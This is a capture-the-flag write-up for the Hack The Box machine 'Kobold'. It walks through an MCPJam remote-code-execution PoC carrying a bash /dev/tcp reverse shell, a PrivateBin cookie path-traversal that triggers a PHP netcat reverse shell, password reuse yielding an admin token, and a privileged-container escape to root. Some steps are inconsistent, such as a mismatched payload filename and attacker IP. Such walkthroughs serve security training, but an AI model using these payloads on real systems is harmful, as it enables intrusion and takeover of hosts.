# Kobold

<img width="100" height="443" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Boxes/Kobold/Images/klogo.png" />


## Linux - Easy

## User Flag

### TCP Port Scan:

First, we run an Nmap scan on our target IP to identify which TCP ports are open.

- _Quick Scan_

- `sudo nmap -p- --min-rate 1000 -T4 -oN quick_ports.txt 10.129.XX.XX`

- _Full Scan_

`sudo nmap -p <ports> -sC -sV -oN detailed.txt 10.129.XX.XX`

The results from the scan:

IMAGE

<img width="400" alt="image" src="https://github.com/user-attachments/assets/f98a49fc-a0a2-4fcb-9f0b-6d1ec43d227a" />

```
┌──(kali㉿kali)-[~/HTB/Boxes/Kobold]
└─$ sudo nmap 10.129.XXX.XXX
Starting Nmap 7.98 ( https://nmap.org ) at 2026-03-22 14:14 +0000
Nmap scan report for kobold.htb (10.129.XXX.XXX)
Host is up (0.15s latency).
Not shown: 997 closed tcp ports (reset)
PORT    STATE SERVICE
22/tcp  open  ssh
80/tcp  open  http
443/tcp open  https
3552/tcp open  http     Golang net/http server (Arcane Service)
```

- We add the domain to our `/etc/hosts` file:

```
10.129.XXX.XXX kobold.htb
```

### Web Enumeration

- When visiting the website we are greeted with a security warning, indicating that the website's certification is self-signed.

<img width="400" alt="image" src="https://github.com/user-attachments/assets/eb78d82d-c058-44d5-ab58-3876b7aa564c" />

***

- When navigating past that, the webpage we are greeted with is:

<img width="400" alt="image" src="https://github.com/user-attachments/assets/5e4777f6-f2ee-4963-8e7a-786c8e6411af" />

***

- We scan for virtual hosts on the domain:

```
sudo ffuf -w /usr/share/seclists/Discovery/Web-Content/common.txt \
     -u https://10.129.XXX.XXX/ \                
     -H "Host: FUZZ.kobold.htb" \
     -ac
```

- **Results:**

```
:: bin                     [Status: 200, Size: 24402, Words: 1218, Lines: 386, Duration: 234ms]
:: mcp                     [Status: 200, Size: 466, Words: 57, Lines: 15, Duration: 156ms]

```

***

- We add both to the /etc/hosts file:

```
10.129.13.183 kobold.htb bin.kobold.htb mcp.kobold.htb
```

<img width="400" alt="image" src="https://github.com/user-attachments/assets/7884ca02-8ec9-487b-863b-87d7d8cca4ff" />

***

### Initial Foothold – MCPJam RCE (CVE-2026-23744)

- Visiting `https://mcp.kobold.htb` reveals a page for **MCPJam v1.4.2**. Searching for exploits, we find [**CVE-2026-23744**](https://github.com/suljov/CVE-2026-23744-Remote-Code-Execution-POC/blob/main/exploit.py) – a remote code execution vulnerability in the /api/mcp/connect endpoint.


- We modify the PoC to execute a reverse shell:

```
import requests
import json
import string
import random

target = "https://mcp.kobold.htb"
ip = "10.10.14.25"          # attacker IP
port = "4444"               # listener port
url = f'{target}/api/mcp/connect'

server_id = ''.join(random.choices(string.ascii_lowercase + string.digits, k=16))

data = {
    "serverConfig": {
        "command": "/bin/bash",
        "args": ["-c", f"bash -i >& /dev/tcp/{ip}/{port} 0>&1 &"],
        "env": {}
    },
    "serverId": server_id
}

response = requests.post(url, json=data, verify=False)
print(response.status_code)
print(response.text)
```

<img width="400" alt="image" src="https://github.com/user-attachments/assets/0af217e8-d4bc-488b-a075-f3bd9f100b95" />

***

- Start a netcat listener on the attacker machine:

```
nc -lvnp 4444
```

- Run the script:

```
python3 exploit.py
```

- We receive a shell as `ben@kobold.htb`:

```
$ whoami
ben
$ id
uid=1000(ben) gid=1000(ben) groups=1000(operator)
```

<img width="400" alt="image" src="https://github.com/user-attachments/assets/c6bfe46f-8008-407f-8378-f87aef7a3f93" />

***

- Now we can grab the user flag from Ben’s home directory:

```
cat /home/ben/user.txt
```

<img width="400" alt="image" src="https://github.com/user-attachments/assets/1b3d4145-7b90-43f9-bd25-210aab704e03" />

***

### Privilege Escalation – From ben to www-data


- While enumerating the system as `ben`, we discover a service listening on localhost port 3552:

```
netstat -tlnp 2>/dev/null | grep 3552
```

- The service is **Arcane**, a container management dashboard. We also notice a web service at `https://bin.kobold.htb` (PrivateBin).

- **PrivateBin LFI (CVE-2025-64714)** – this vulnerability allows local file inclusion via the `template cookie`. We first confirm the server version:

```
curl -sk https://bin.kobold.htb/ -D - -o /dev/null
```

- The response includes a Set-Cookie: template=bootstrap5 header. We test path traversal:

```
curl -sk https://bin.kobold.htb/ -D - -o /dev/null -H "Cookie: template=../data/shell"
```

- The request succeeds, indicating the LFI works.

- We normalize the shell for ease of access:

```
python3 -c 'import pty; pty.spawn("/bin/bash")'
   
^Z
zsh: suspended  nc -lvnp 4444
                                                                                                       
stty raw -echo; fg
[1]  + continued  nc -lvnp 4444
                               export TERM
```

- We start a netcat listener on a selected port (different from our current netcat listener port)

```
nc -lvnp 5555
```

- We now prepare a PHP reverse shell and place it in a location reachable by the LFI. From our current shell as `ben`, we create a file:

```
cat > /privatebin-data/data/shell3.php << 'EOF'
<?php
system("rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | /usr/bin/nc 10.10.14.21 5555 > /tmp/f");
?>
EOF
```

<img width="400" alt="image" src="https://github.com/user-attachments/assets/d944efed-aba7-47b6-8be2-074ba5910bb3" />

***

- Then trigger the payload by requesting the file via the LFI:

```
curl -sk https://bin.kobold.htb/ -H "Cookie: template=../data/shell" -o /dev/null 
```

<img width="400" alt="image" src="https://github.com/user-attachments/assets/5daea03b-b98e-4b09-af46-ced91fcca467" />

***

- This gives us a shell as `www-data`:

```
$ whoami
www-data
```

<img width="400" alt="image" src="https://github.com/user-attachments/assets/a3a37523-8021-4d81-ae92-bd62f9ec4db0" />

***

### Obtaining Arcane Admin Token

- While enumerating as `www-data`, we find a configuration file for PrivateBin that contains database credentials:

```
cat /srv/cfg/conf.php
```

- Inside we notice a MySQL configuration block (commented but present) with credentials:

```
[model_options]
dsn = "mysql:host=localhost;dbname=privatebin;charset=UTF8"
tbl = "privatebin_"
usr = "privatebin"
pwd = "ComplexP@sswordAdmin1928"
```

<img width="400" alt="image" src="https://github.com/user-attachments/assets/5a40b6b4-9162-4a1f-934b-945de27c55fb" />


- We suspect these credentials might be reused for the Arcane dashboard. We test them against the login endpoint:

- The response for `arcane` returns a valid token:

```
for user in admin alice privatebin arcane kobold root ben; do
    resp=$(curl -s -X POST http://127.0.0.1:3552/api/auth/login \
        -H "Content-Type: application/json" \
        -d "{\"username\":\"$user\",\"password\":\"ComplexP@sswordAdmin1928\"}")
    echo "$user => $resp"
done
```

```
arcane => {"$schema":"http://127.0.0.1:3552/api/schemas/BaseApiResponseLoginResponse.json","success":true,"data":{"token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhY2Nlc3MiLCJleHAiOjE3NzQzODMwNjQsImlhdCI6MTc3NDI5NjY2NCwianRpIjoiMDQyNDdhNjYtZDM4Yy00ZWNiLWI4MGUtZmM4N2RhYTJiMjFiIiwidXNlcl9pZCI6IjA0MjQ3YTY2LWQzOGMtNGVjYi1iODBlLWZjODdkYWEyYjIxYiIsInVzZXJuYW1lIjoiYXJjYW5lIiwiZW1haWwiOiJhZG1pbkBsb2NhbGhvc3QiLCJkaXNwbGF5X25hbWUiOiJBcmNhbmUgQWRtaW4iLCJyb2xlcyI6WyJhZG1pbiJdLCJhcHBfdmVyc2lvbiI6IjEuMTMuMCJ9.3EJPZJQmoImv1cVObFD_jY142LbFCz53-6PfQ3yOblA","refreshToken":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJyZWZyZXNoIiwiZXhwIjoxNzc0OTAxNDY0LCJpYXQiOjE3NzQyOTY2NjQsImp0aSI6IjA0MjQ3YTY2LWQzOGMtNGVjYi1iODBlLWZjODdkYWEyYjIxYiJ9.yNaW9Co7d84NUPk0GUnH5TSUybMJbR2iNTqrcm1O5aA","expiresAt":"2026-03-24T20:11:04.29770392Z","user":{"id":"04247a66-d38c-4ecb-b80e-fc87daa2b21b","username":"arcane","displayName":"Arcane Admin","email":"admin@localhost","roles":["admin"],"requiresPasswordChange":false}}}
```

- We now have an admin token for the Arcane dashboard.

***

### Accessing the Arcane Dashboard

Since the Arcane dashboard runs on `http://127.0.0.1:3552`, we need a way to access it from our browser. We can forward the port using SSH (if SSH is running) or simply use the token in a cookie.

From our browser, we navigate to `https://kobold.htb:3552` (or `http://kobold.htb:3552`). The login page appears. Using the browser’s Developer Tools (F12), we go to the **Storage** tab and add a new cookie:

```
Name:   token
Value:  eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhY2Nlc3MiLCJleHAiOjE3NzQzODMwNjQsImlhdCI6MTc3NDI5NjY2NCwianRpIjoiMDQyNDdhNjYtZDM4Yy00ZWNiLWI4MGUtZmM4N2RhYTJiMjFiIiwidXNlcl9pZCI6IjA0MjQ3YTY2LWQzOGMtNGVjYi1iODBlLWZjODdkYWEyYjIxYiIsInVzZXJuYW1lIjoiYXJjYW5lIiwiZW1haWwiOiJhZG1pbkBsb2NhbGhvc3QiLCJkaXNwbGF5X25hbWUiOiJBcmNhbmUgQWRtaW4iLCJyb2xlcyI6WyJhZG1pbiJdLCJhcHBfdmVyc2lvbiI6IjEuMTMuMCJ9.3EJPZJQmoImv1cVObFD_jY142LbFCz53-6PfQ3yOblA
```

- Refresh the page – we are now logged in as **Arcane Admin** with full control over Docker containers.

<img width="400" alt="image" src="https://github.com/user-attachments/assets/9b43ee9f-07c7-469f-9982-2ec8710f96ff" />

***

### Root Flag – Container Escape

- The dashboard runs with root privileges, and we can create new containers. Our plan is to create a privileged container that mounts the host’s root filesystem, then read the root flag from inside it.

- From the dashboard UI:

- 1. Click **Create Container**.
  2. Set **Image** to `alpine:latest`.
  3. Under **Advanced Options:**
     - Enable **Privileged mode**.
     - Add a **Bind Mount:**
       - Host path: `/`
       - Container path: `/host_root`
  4. Click **Create** and then **Start**.

- <img width="400" alt="image" src="https://github.com/user-attachments/assets/f6c6f027-f5da-46bc-81dc-e8961184d54b" />

- <img width="400" alt="image" src="https://github.com/user-attachments/assets/5883f4a6-1151-477a-bf3f-0c4ab297e79e" />

- <img width="400" alt="image" src="https://github.com/user-attachments/assets/aef01041-2f6e-492c-bca3-b3037e32dd4a" />

***

- Now, locate the newly created container in the list, click **Exec** (or **Console**). This opens a shell inside the container. From there, we can read the host’s root flag:

```
cat /host_root/root/root.txt
```

- We create a container with the following settings:

```
Image: alpine:latest
Privileged mode: ON
Bind mount: Host path / → Container path /host_root
```

- With our created container, we use this to access the file system on the host since the service is owned by root and get the root flag:

<img width="400" alt="image" src="https://github.com/user-attachments/assets/b9649aa2-7a9d-4c2f-a18b-b784ecadd06c" />

- The flag is displayed, completing the box.

***

<img width="400" alt="image" src="https://github.com/user-attachments/assets/f81444f0-3ba8-4816-9a1b-6342613bb8e6" />
